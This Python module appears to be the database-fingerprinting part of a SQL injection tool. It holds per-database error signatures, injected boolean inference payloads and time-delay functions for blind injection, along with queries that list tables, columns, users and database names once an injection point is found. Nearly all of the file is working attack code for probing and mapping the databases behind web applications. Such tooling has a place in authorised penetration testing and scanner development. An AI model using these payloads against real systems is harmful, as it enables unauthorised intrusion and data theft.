"""Database Management System detection and fingerprinting."""

import re
from typing import Dict, List, Optional, Tuple
from dataclasses import dataclass


@dataclass
class DBMSSignature:
    """DBMS signature for detection."""
    name: str
    error_patterns: List[str]
    banner_queries: List[str]  # Queries to extract version
    concat_syntax: str
    comment_syntax: str
    string_quote: str


class DBMSDetector:
    """Detect and fingerprint database management systems."""

    SIGNATURES = {
        'mysql': DBMSSignature(
            name='MySQL',
            error_patterns=[
                r"SQL syntax.*MySQL",
                r"Warning.*mysql_",
                r"MySqlException",
                r"valid MySQL result",
                r"check the manual that corresponds to your (MySQL|MariaDB) server version",
                r"MySqlClient\.",
                r"com\.mysql\.jdbc",
                r"You have an error in your SQL syntax",
                r"mysql_fetch_array\(\)",
            ],
            banner_queries=[
                "SELECT VERSION()",
                "SELECT @@version",
                "SELECT @@version_comment",
            ],
            concat_syntax="CONCAT({0},{1})",
            comment_syntax="-- ",
            string_quote="'"
        ),
        'postgresql': DBMSSignature(
            name='PostgreSQL',
            error_patterns=[
                r"PostgreSQL.*ERROR",
                r"Warning.*\Wpg_",
                r"valid PostgreSQL result",
                r"Npgsql\.",
                r"PG::SyntaxError:",
                r"org\.postgresql\.util\.PSQLException",
                r"ERROR:\s+syntax error at or near",
                r"ERROR: parser: parse error at or near",
            ],
            banner_queries=[
                "SELECT version()",
                "SHOW server_version",
            ],
            concat_syntax="{0}||{1}",
            comment_syntax="-- ",
            string_quote="'"
        ),
        'mssql': DBMSSignature(
            name='Microsoft SQL Server',
            error_patterns=[
                r"Driver.*SQL[\-\_\ ]*Server",
                r"OLE DB.*SQL Server",
                r"SQL Server.*Driver",
                r"Warning.*mssql_",
                r"System\.Data\.SqlClient\.SqlException",
                r"Microsoft SQL Native Client error",
                r"ODBC SQL Server Driver",
                r"SQLServer JDBC Driver",
                r"Unclosed quotation mark after the character string",
            ],
            banner_queries=[
                "SELECT @@version",
                "SELECT SERVERPROPERTY('productversion')",
            ],
            concat_syntax="{0}+{1}",
            comment_syntax="-- ",
            string_quote="'"
        ),
        'oracle': DBMSSignature(
            name='Oracle',
            error_patterns=[
                r"\bORA-[0-9][0-9][0-9][0-9]",
                r"Oracle error",
                r"Oracle.*Driver",
                r"Warning.*\Woci_",
                r"Warning.*\Wora_",
                r"oracle\.jdbc\.driver",
                r"quoted string not properly terminated",
            ],
            banner_queries=[
                "SELECT banner FROM v$version WHERE ROWNUM=1",
                "SELECT version FROM v$instance",
            ],
            concat_syntax="{0}||{1}",
            comment_syntax="-- ",
            string_quote="'"
        ),
        'sqlite': DBMSSignature(
            name='SQLite',
            error_patterns=[
                r"SQLite/JDBCDriver",
                r"SQLite\.Exception",
                r"System\.Data\.SQLite\.SQLiteException",
                r"Warning.*sqlite_",
                r"Warning.*SQLite3::",
                r"\[SQLITE_ERROR\]",
                r"SQLite error \d+:",
                r"sqlite3\.OperationalError:",
                r"SQLITE_CONSTRAINT",
                r"sqlite3_prepare",
            ],
            banner_queries=[
                "SELECT sqlite_version()",
            ],
            concat_syntax="{0}||{1}",
            comment_syntax="-- ",
            string_quote="'"
        ),
        'cassandra': DBMSSignature(
            name='Apache Cassandra',
            error_patterns=[
                r"InvalidRequestException",
                r"SyntaxException",
                r"com\.datastax\.driver",
                r"CassandraException",
                r"NoHostAvailableException",
                r"UnavailableException",
                r"ReadTimeoutException",
                r"WriteTimeoutException",
                r"ALLOW FILTERING",
                r"cassandra\.cluster",
            ],
            banner_queries=[
                "SELECT release_version FROM system.local",
            ],
            concat_syntax="{0}+{1}",
            comment_syntax="/* */",
            string_quote="'"
        ),
        'db2': DBMSSignature(
            name='IBM DB2',
            error_patterns=[
                r"DB2 SQL Error",
                r"SQLCODE",
                r"SQLSTATE",
                r"CLI0109E",
                r"DB21034E",
                r"SQL0\d+",
                r"com\.ibm\.db2",
                r"SYSIBM",
                r"SYSCAT",
                r"DB2 Version",
                r"IBM Database",
                r"db2\.jcc",
            ],
            banner_queries=[
                "SELECT service_level FROM table(sysproc.env_get_inst_info()) AS instanceinfo",
                "SELECT getvariable('sysibm.version') FROM sysibm.sysdummy1",
            ],
            concat_syntax="{0}||{1}",
            comment_syntax="-- ",
            string_quote="'"
        ),
    }

    # Inference payloads for each DBMS
    INFERENCE_PAYLOADS = {
        'mysql': [
            ("' AND CONNECTION_ID()=CONNECTION_ID()-- -", True),
            ("' AND ISNULL(1/0)-- -", False),  # MySQL specific
            ("' AND MID('a',1,1)='a'-- -", True),
        ],
        'postgresql': [
            ("' AND CURRENT_DATABASE()=CURRENT_DATABASE()-- -", True),
            ("' AND 1::int=1-- -", True),  # PostgreSQL type casting
            ("' AND PG_SLEEP(0)=''-- -", True),
        ],
        'mssql': [
            ("' AND @@SERVERNAME=@@SERVERNAME-- -", True),
            ("' AND UNICODE('a')=97-- -", True),
            ("' AND DB_NAME()=DB_NAME()-- -", True),
        ],
        'oracle': [
            ("' AND ROWNUM=ROWNUM-- -", True),
            ("' AND BITAND(1,1)=1-- -", True),
            ("' AND SYSDATE=SYSDATE-- -", True),
        ],
        'sqlite': [
            ("' AND TYPEOF(1)='integer'-- -", True),
            ("' AND SQLITE_VERSION()=SQLITE_VERSION()-- -", True),
            ("' AND GLOB('*','')=''-- -", True),
        ],
        'cassandra': [
            # Cassandra has limited inference capabilities
            ("' ALLOW FILTERING;--", True),
        ],
        'db2': [
            ("' AND (SELECT 1 FROM sysibm.sysdummy1)=1-- -", True),
            ("' AND CURRENT SERVER=CURRENT SERVER-- -", True),
            ("' AND (SELECT user FROM sysibm.sysdummy1)!='x'-- -", True),
        ],
    }

    def __init__(self, requester, response_analyzer):
        self.requester = requester
        self.response_analyzer = response_analyzer
        self.detected_dbms: Optional[str] = None
        self.confidence: float = 0.0
        self.version: Optional[str] = None

    def detect_from_error(self, content: str) -> Tuple[Optional[str], float]:
        """Detect DBMS from error message in content."""
        for dbms_key, signature in self.SIGNATURES.items():
            for pattern in signature.error_patterns:
                if re.search(pattern, content, re.IGNORECASE):
                    return dbms_key, 1.0  # High confidence from error message

        return None, 0.0

    def detect_from_inference(self, url: str, injection_point,
                              injector) -> Tuple[Optional[str], float]:
        """Detect DBMS using inference-based payloads."""
        scores = {dbms: 0 for dbms in self.SIGNATURES}

        for dbms_key, payloads in self.INFERENCE_PAYLOADS.items():
            for payload, expected_true in payloads:
                request = injector.build_request(injection_point, payload)

                resp, _ = self.requester.request(
                    method=request['method'],
                    url=request['url'],
                    data=request['data'],
                    headers=request['headers'],
                    cookies=request['cookies']
                )

                if resp is None:
                    continue

                # Check if response indicates the payload worked
                is_different = self.response_analyzer.is_different(resp)

                if expected_true and not is_different:
                    scores[dbms_key] += 1
                elif not expected_true and is_different:
                    scores[dbms_key] += 1

        # Find DBMS with highest score
        if max(scores.values()) > 0:
            best_dbms = max(scores, key=scores.get)
            confidence = scores[best_dbms] / len(self.INFERENCE_PAYLOADS[best_dbms])
            return best_dbms, confidence

        return None, 0.0

    def detect(self, url: str, content: str = None,
               injection_point=None, injector=None) -> Dict:
        """
        Main detection method combining multiple techniques.

        Returns dict with detection results.
        """
        results = {
            'detected': False,
            'dbms': None,
            'confidence': 0.0,
            'method': None,
            'version': None
        }

        # Try error-based detection first
        if content:
            dbms, confidence = self.detect_from_error(content)
            if dbms:
                results.update({
                    'detected': True,
                    'dbms': dbms,
                    'confidence': confidence,
                    'method': 'error'
                })
                self.detected_dbms = dbms
                self.confidence = confidence
                return results

        # Try inference-based detection
        if injection_point and injector:
            dbms, confidence = self.detect_from_inference(
                url, injection_point, injector
            )
            if dbms and confidence > 0.5:
                results.update({
                    'detected': True,
                    'dbms': dbms,
                    'confidence': confidence,
                    'method': 'inference'
                })
                self.detected_dbms = dbms
                self.confidence = confidence
                return results

        return results

    def get_signature(self, dbms: str = None) -> Optional[DBMSSignature]:
        """Get signature for a DBMS."""
        dbms = dbms or self.detected_dbms
        return self.SIGNATURES.get(dbms)

    def get_comment_syntax(self) -> str:
        """Get comment syntax for detected DBMS."""
        sig = self.get_signature()
        return sig.comment_syntax if sig else "-- "

    def get_concat_syntax(self) -> str:
        """Get string concatenation syntax for detected DBMS."""
        sig = self.get_signature()
        return sig.concat_syntax if sig else "CONCAT({0},{1})"

    def get_banner_queries(self) -> List[str]:
        """Get version extraction queries for detected DBMS."""
        sig = self.get_signature()
        return sig.banner_queries if sig else []


class DBMSSpecific:
    """DBMS-specific query builders."""

    @staticmethod
    def get_tables_query(dbms: str) -> str:
        """Get query to list tables."""
        queries = {
            'mysql': ("SELECT table_name FROM information_schema.tables "
                      "WHERE table_schema=database()"),
            'postgresql': ("SELECT table_name FROM information_schema.tables "
                           "WHERE table_schema='public'"),
            'mssql': "SELECT name FROM sys.tables",
            'oracle': "SELECT table_name FROM all_tables WHERE owner=USER",
            'sqlite': "SELECT name FROM sqlite_master WHERE type='table'",
            'cassandra': ("SELECT table_name FROM system_schema.tables "
                          "WHERE keyspace_name='{keyspace}'"),
            'db2': "SELECT table_name FROM sysibm.tables",
        }
        return queries.get(dbms, queries['mysql'])

    @staticmethod
    def get_columns_query(dbms: str, table: str) -> str:
        """Get query to list columns for a table."""
        queries = {
            'mysql': (f"SELECT column_name FROM information_schema.columns "
                      f"WHERE table_name='{table}'"),
            'postgresql': (f"SELECT column_name FROM information_schema.columns "
                           f"WHERE table_name='{table}'"),
            'mssql': (f"SELECT column_name FROM information_schema.columns "
                      f"WHERE table_name='{table}'"),
            'oracle': (f"SELECT column_name FROM all_tab_columns "
                       f"WHERE table_name='{table}'"),
            'sqlite': f"PRAGMA table_info({table})",
            'cassandra': (f"SELECT column_name FROM system_schema.columns "
                          f"WHERE table_name='{table}'"),
            'db2': f"SELECT name FROM sysibm.syscolumns WHERE tbname='{table}'",
        }
        return queries.get(dbms, queries['mysql'])

    @staticmethod
    def get_current_user_query(dbms: str) -> str:
        """Get query to get current database user."""
        queries = {
            'mysql': "SELECT user()",
            'postgresql': "SELECT current_user",
            'mssql': "SELECT SYSTEM_USER",
            'oracle': "SELECT USER FROM dual",
            'sqlite': "SELECT 'sqlite_user'",
            'cassandra': "SELECT 'cassandra_user'",  # No user function in CQL
            'db2': "SELECT user FROM sysibm.sysdummy1",
        }
        return queries.get(dbms, queries['mysql'])

    @staticmethod
    def get_current_db_query(dbms: str) -> str:
        """Get query to get current database name."""
        queries = {
            'mysql': "SELECT database()",
            'postgresql': "SELECT current_database()",
            'mssql': "SELECT DB_NAME()",
            'oracle': "SELECT ora_database_name FROM dual",
            'sqlite': "SELECT 'main'",
            'cassandra': "SELECT keyspace_name FROM system_schema.keyspaces LIMIT 1",
            'db2': "SELECT current server FROM sysibm.sysdummy1",
        }
        return queries.get(dbms, queries['mysql'])

    @staticmethod
    def get_sleep_function(dbms: str, seconds: int) -> str:
        """Get sleep function for DBMS."""
        # Heavy query delay for SQLite (no built-in sleep)
        sqlite_heavy = "LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2))))"
        # Heavy query for DB2 (no built-in sleep)
        db2_heavy = ("(SELECT COUNT(*) FROM sysibm.columns t1, "
                     "sysibm.columns t2, sysibm.columns t3)")
        functions = {
            'mysql': f"SLEEP({seconds})",
            'postgresql': f"pg_sleep({seconds})",
            'mssql': f"WAITFOR DELAY '0:0:{seconds}'",
            'oracle': f"DBMS_PIPE.RECEIVE_MESSAGE('a',{seconds})",
            'sqlite': sqlite_heavy,
            'cassandra': None,  # No sleep function in CQL
            'db2': db2_heavy,
        }
        return functions.get(dbms, functions['mysql'])
